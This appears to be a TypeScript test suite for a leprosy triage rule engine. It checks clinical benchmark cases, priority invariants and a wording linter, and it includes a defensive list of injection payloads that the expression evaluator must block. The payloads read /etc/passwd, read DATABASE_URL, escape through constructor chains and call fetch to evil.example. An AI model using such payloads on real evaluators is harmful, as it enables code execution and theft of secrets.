import { evaluateV2 } from '../engine';
import { CATALOGO_HANSENIASE_V2 } from '../catalog.hanseniase';
import { BENCHMARK_20_CASES } from './cases.fixture';
import { evaluateCondition, RuleEngineError } from '../../ruleEngine';
import { isPriorityAtLeast, PRIORITY_ORDER } from '../types';
import { validateRuleCatalog } from '../catalog';

export function runTests(): { total: number; passed: number; failed: number; errors: string[] } {
  let passed = 0;
  let failed = 0;
  const errors: string[] = [];

  function assert(condition: boolean, msg: string) {
    if (condition) {
      passed++;
    } else {
      failed++;
      errors.push(msg);
      console.error(`❌ FALHA: ${msg}`);
    }
  }

  console.log('🧪 Iniciando Bateria de Testes do Motor de Triagem v2...');

  // ─────────────────────────────────────────────────────────
  // 1. Execução dos 20 Casos de Benchmark Clínico (Seção 13.1)
  // ─────────────────────────────────────────────────────────
  console.log('📋 Testando 20 casos de referência clínica...');
  for (const c of BENCHMARK_20_CASES) {
    try {
      const decision = evaluateV2(c.input, CATALOGO_HANSENIASE_V2, {
        politicaContato: { contatoNuncaExaminado: 'NIVEL_2' },
      });

      assert(
        decision.prioridade === c.esperado.prioridade,
        `Caso #${c.id} [${c.nome}]: Esperava prioridade ${c.esperado.prioridade}, obteve ${decision.prioridade}`
      );

      for (const need of c.esperado.necessidadesContem) {
        assert(
          decision.necessidades.includes(need),
          `Caso #${c.id} [${c.nome}]: Esperava necessidade '${need}' presente em [${decision.necessidades.join(', ')}]`
        );
      }

      if (c.esperado.regraEsperada) {
        const hit = decision.regrasDisparadas.some(r => r.id === c.esperado.regraEsperada);
        assert(
          hit,
          `Caso #${c.id} [${c.nome}]: Esperava disparo da regra '${c.esperado.regraEsperada}'`
        );
      }
    } catch (err: any) {
      assert(false, `Caso #${c.id} [${c.nome}] lançou erro inesperado: ${err.message}`);
    }
  }

  // ─────────────────────────────────────────────────────────
  // 2. Invariantes Clínicas (INV-1 a INV-5 e Monotonicidade)
  // ─────────────────────────────────────────────────────────
  console.log('🛡️ Testando invariantes clínicas...');

  // INV-1: Camada 1 nunca é rebaixada
  const casoCamada1 = evaluateV2(
    {
      profile: 'SUSPEITO',
      municipalityId: 'arari',
      responses: {
        MANCHA_PRESENTE: 'sim',
        MANCHA_SENSIBILIDADE: 'alterada', // R1 -> NIVEL_3
      },
    },
    CATALOGO_HANSENIASE_V2
  );
  assert(
    casoCamada1.prioridade === 'NIVEL_3' && casoCamada1.camadaDecisora === 1,
    'INV-1: Camada 1 travada em NIVEL_3'
  );

  // INV-2: Adicionar APOIO_PSICOSSOCIAL NUNCA muda a prioridade clínica
  for (const c of BENCHMARK_20_CASES) {
    const inputSem = { ...c.input, responses: { ...c.input.responses } };
    delete inputSem.responses['QUER_CONVERSAR'];

    const inputCom = { ...c.input, responses: { ...c.input.responses, QUER_CONVERSAR: 'sim' } };

    const decSem = evaluateV2(inputSem, CATALOGO_HANSENIASE_V2);
    const decCom = evaluateV2(inputCom, CATALOGO_HANSENIASE_V2);

    assert(
      decSem.prioridade === decCom.prioridade,
      `INV-2 no Caso #${c.id}: QUER_CONVERSAR alterou a prioridade de ${decSem.prioridade} para ${decCom.prioridade}`
    );
    assert(
      decCom.necessidades.includes('APOIO_PSICOSSOCIAL'),
      `INV-2 no Caso #${c.id}: QUER_CONVERSAR não incluiu a tag APOIO_PSICOSSOCIAL`
    );
  }

  // INV-4: Perfil CONTATO com exposição relevante NUNCA produz NIVEL_0
  const contatoAssintomatico = evaluateV2(
    {
      profile: 'CONTATO',
      municipalityId: 'arari',
      responses: {
        CONTATO_RELEVANTE: 'sim',
        CONTATO_JA_EXAMINADO: 'sim', // Já examinado -> NIVEL_1
      },
    },
    CATALOGO_HANSENIASE_V2
  );
  assert(
    contatoAssintomatico.prioridade !== 'NIVEL_0',
    'INV-4: Contato com exposição relevante nunca sai em NIVEL_0'
  );

  // INV-5: falhaSegura.ativa === true implica prioridade >= NIVEL_2
  const casoDuvida = evaluateV2(
    {
      profile: 'SUSPEITO',
      municipalityId: 'arari',
      responses: {
        MANCHA_PRESENTE: 'sim',
        MANCHA_SENSIBILIDADE: 'nao_sei', // crítico em dúvida
      },
    },
    CATALOGO_HANSENIASE_V2
  );
  assert(
    casoDuvida.falhaSegura.ativa && isPriorityAtLeast(casoDuvida.prioridade, 'NIVEL_2'),
    'INV-5: Falha segura força prioridade >= NIVEL_2'
  );

  // Monotonicidade: acrescentar sintomas positivos nunca reduz prioridade
  const decBase = evaluateV2(
    {
      profile: 'SUSPEITO',
      municipalityId: 'arari',
      responses: { MANCHA_PRESENTE: 'sim' },
    },
    CATALOGO_HANSENIASE_V2
  );
  const decAgravada = evaluateV2(
    {
      profile: 'SUSPEITO',
      municipalityId: 'arari',
      responses: { MANCHA_PRESENTE: 'sim', FRAQUEZA: 'sim' },
    },
    CATALOGO_HANSENIASE_V2
  );
  assert(
    isPriorityAtLeast(decAgravada.prioridade, decBase.prioridade),
    'Monotonicidade: adicionar sintoma positivo elevou ou manteve a prioridade'
  );

  // ─────────────────────────────────────────────────────────
  // 3. Testes de Segurança do RuleEngine (Seção 3.5)
  // ─────────────────────────────────────────────────────────
  console.log('🔒 Testando segurança do RuleEngine contra RCE e injeções...');

  const PAYLOADS_MALICIOSOS = [
    'process.exit(1)',
    'require("fs").readFileSync("/etc/passwd")',
    'hasVal("A","b") || global.process.env.DATABASE_URL',
    'constructor.constructor("return process")()',
    '(()=>{})()',
    'hasVal("A","b"); fetch("https://evil.example")',
    'hasVal("A","b") || this.x',
    '__proto__',
    'hasVal("A","b\\") || true || hasVal(\\"A","b")',
    'hasVal("A","b") && [].constructor',
    'ordinalAtLeast("A", 9)', // 9 está fora do range 0-3 permitido
    'hasFoo("A","b")', // Função desconhecida -> deve ser rejeitada, não false silencioso
  ];

  for (const payload of PAYLOADS_MALICIOSOS) {
    let bloqueou = false;
    try {
      evaluateCondition(payload, { responses: {}, profile: 'SUSPEITO', faixaEtaria: null, ordinals: {} });
    } catch (e: any) {
      if (e instanceof RuleEngineError && (e.code === 'EXPR_NAO_SANITIZADA' || e.code === 'PARSER_ERROR')) {
        bloqueou = true;
      }
    }
    assert(bloqueou, `Segurança: Payload malicioso deve ser bloqueado: ${payload}`);
  }

  // ─────────────────────────────────────────────────────────
  // 4. Linter de Linguagem e Termos Proibidos (Seção 4.3)
  // ─────────────────────────────────────────────────────────
  console.log('📖 Testando linter de linguagem médica e termos proibidos...');

  let linterRejeitou = false;
  try {
    const catalogoInvalido = JSON.parse(JSON.stringify(CATALOGO_HANSENIASE_V2));
    catalogoInvalido.camada1[0].motivo = 'Você tem hanseníase confirmada';
    validateRuleCatalog(catalogoInvalido);
  } catch (err: any) {
    if (err.message.includes('termo proibido')) {
      linterRejeitou = true;
    }
  }
  assert(linterRejeitou, 'Linter de linguagem: Rejeitou motivo com termo proibido');

  const total = passed + failed;
  console.log(`\n🏁 Resultado: ${passed}/${total} asserções passaram com sucesso.`);
  if (failed > 0) {
    console.error(`⚠️ ${failed} asserções falharam!`);
  } else {
    console.log('🎉 Todos os testes do Motor de Triagem v2 passaram com 100% de sucesso!');
  }

  return { total, passed, failed, errors };
}
